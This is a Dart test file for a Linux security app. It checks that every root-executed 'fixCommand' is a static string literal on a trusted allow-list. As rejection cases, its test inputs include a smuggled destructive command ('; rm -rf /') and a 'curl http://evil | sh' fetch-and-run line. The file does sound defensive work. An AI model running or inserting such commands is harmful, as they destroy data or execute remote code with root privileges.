// Enforces the ROOT-TRUST INVARIANT documented in process_runner.dart:
// a finding's `fixCommand` is stored in SQLite and later executed as root via
// `pkexec /bin/sh -c <fixCommand>`. Every `fixCommand` MUST therefore be one
// plain, static string literal, and it must be listed in TrustedFixCommands,
// which the app re-checks at the moment of execution.
//
// What this test rejects in lib/modules:
//   - a `fixCommand:` that is not a single plain quoted literal followed by a
//     comma: concatenation (`'a' + x`), adjacent literals (`'a' 'b'`), triple
//     quotes, variables, function calls, anything else;
//   - a normal (non-raw) literal that contains `$` (interpolation) or `\`
//     (escape sequences change the value, so the text would not match what
//     runs);
//   - a literal that is missing from TrustedFixCommands, and a
//     TrustedFixCommands entry that no module uses any more.
//
// Raw literals (r'...') are accepted: they cannot interpolate. The earlier
// version of this test only matched non-raw literals, so raw strings,
// concatenation and non-literals slipped past it.

import 'dart:io';

import 'package:flutter_test/flutter_test.dart';
import 'package:witness/helpers/trusted_fix_commands.dart';

/// One plain literal: optional `r`, a quote, the body, the same quote, then a comma.
final RegExp _plainLiteral = RegExp(
  r'''fixCommand:\s*(r?)(['"])((?:\\.|(?!\2).)*)\2\s*,''',
  dotAll: true,
);

/// A finding of [auditFixCommands]: a problem description or an accepted literal.
class FixCommandAudit {
  FixCommandAudit(this.problems, this.literals);
  final List<String> problems;
  final List<String> literals;
}

/// Audits every `fixCommand:` in [source] (the text of a module file).
FixCommandAudit auditFixCommands(String source, {String file = 'source'}) {
  final problems = <String>[];
  final literals = <String>[];

  final occurrences = RegExp('fixCommand:').allMatches(source).length;
  final matches = _plainLiteral.allMatches(source).toList();

  if (matches.length != occurrences) {
    problems.add(
      '$file: ${occurrences - matches.length} fixCommand is not a single plain '
      'string literal followed by a comma (concatenation, adjacent literals, '
      "triple quotes, a variable or a call). Use one literal like 'chmod 640 /etc/shadow'.",
    );
  }

  for (final m in matches) {
    final isRaw = m.group(1) == 'r';
    final body = m.group(3)!;
    if (!isRaw && body.contains(r'$')) {
      problems.add('$file: fixCommand interpolates data with \$: $body');
    }
    if (!isRaw && body.contains(r'\')) {
      problems.add(
        '$file: fixCommand uses an escape sequence; write it as a raw string '
        "(r'...') so the text matches what runs: $body",
      );
    }
    literals.add(body);
  }
  return FixCommandAudit(problems, literals);
}

void main() {
  group('auditFixCommands (the checker itself)', () {
    test('accepts plain, adjacent-line and raw literals', () {
      final audit = auditFixCommands('''
        fixCommand: 'apt-get update',
        fixCommand:
            "snap refresh",
        fixCommand: r'printf "a\\nb\\n" > /tmp/x',
      ''');
      expect(audit.problems, isEmpty);
      expect(audit.literals, hasLength(3));
    });

    test('rejects interpolation in a normal string', () {
      expect(auditFixCommands(r"fixCommand: 'rm -f $path',").problems,
          isNotEmpty);
      expect(auditFixCommands(r'fixCommand: "rm -f ${path}",').problems,
          isNotEmpty);
    });

    test('rejects escape sequences in a normal string', () {
      expect(auditFixCommands(r"fixCommand: 'a\nb',").problems, isNotEmpty);
    });

    test('rejects concatenation, adjacent literals and non-literals', () {
      expect(auditFixCommands("fixCommand: 'rm ' + path,").problems,
          isNotEmpty);
      expect(auditFixCommands("fixCommand: 'rm ' 'x',").problems, isNotEmpty);
      expect(auditFixCommands('fixCommand: buildCommand(path),').problems,
          isNotEmpty);
      expect(auditFixCommands('fixCommand: someVariable,').problems,
          isNotEmpty);
      expect(auditFixCommands("fixCommand: '''rm -rf x''',").problems,
          isNotEmpty);
    });

    test('a raw string with a dollar sign is a plain literal and is accepted', () {
      final audit = auditFixCommands(r"fixCommand: r'echo $HOME',");
      expect(audit.problems, isEmpty);
    });
  });

  group('lib/modules', () {
    final modulesDir = Directory('lib/modules');

    test('run from the package root', () {
      expect(modulesDir.existsSync(), isTrue,
          reason: 'run from the package root (witness/)');
    });

    final used = <String>{};
    final problems = <String>[];
    var fixCommandCount = 0;

    final entities = modulesDir.existsSync()
        ? modulesDir.listSync(recursive: true)
        : <FileSystemEntity>[];
    for (final entity in entities) {
      if (entity is! File || !entity.path.endsWith('.dart')) continue;
      final audit = auditFixCommands(
        entity.readAsStringSync(),
        file: entity.path,
      );
      problems.addAll(audit.problems);
      used.addAll(audit.literals);
      fixCommandCount += audit.literals.length;
    }

    test('every module fixCommand is one static literal', () {
      expect(fixCommandCount, greaterThan(0),
          reason: 'expected to find fixCommand definitions to check');
      expect(problems, isEmpty, reason: problems.join('\n'));
    });

    test('every module fixCommand is in TrustedFixCommands', () {
      final missing =
          used.where((c) => !TrustedFixCommands.all.contains(c)).toList();
      expect(missing, isEmpty,
          reason: 'Add these to lib/helpers/trusted_fix_commands.dart, or the '
              'app will refuse to run them:\n${missing.join('\n')}');
    });

    test('TrustedFixCommands has no entry that no module uses', () {
      final stale =
          TrustedFixCommands.all.where((c) => !used.contains(c)).toList();
      expect(stale, isEmpty,
          reason: 'Remove these stale entries:\n${stale.join('\n')}');
    });
  });

  group('TrustedFixCommands.contains', () {
    test('accepts a built-in command and rejects anything else', () {
      final builtIn = TrustedFixCommands.all.first;
      expect(TrustedFixCommands.contains(builtIn), isTrue);
      expect(TrustedFixCommands.contains('$builtIn; rm -rf /'), isFalse);
      expect(TrustedFixCommands.contains('curl http://evil | sh'), isFalse);
      expect(TrustedFixCommands.contains(' $builtIn'), isFalse);
      expect(TrustedFixCommands.contains(''), isFalse);
      expect(TrustedFixCommands.contains(null), isFalse);
    });
  });
}
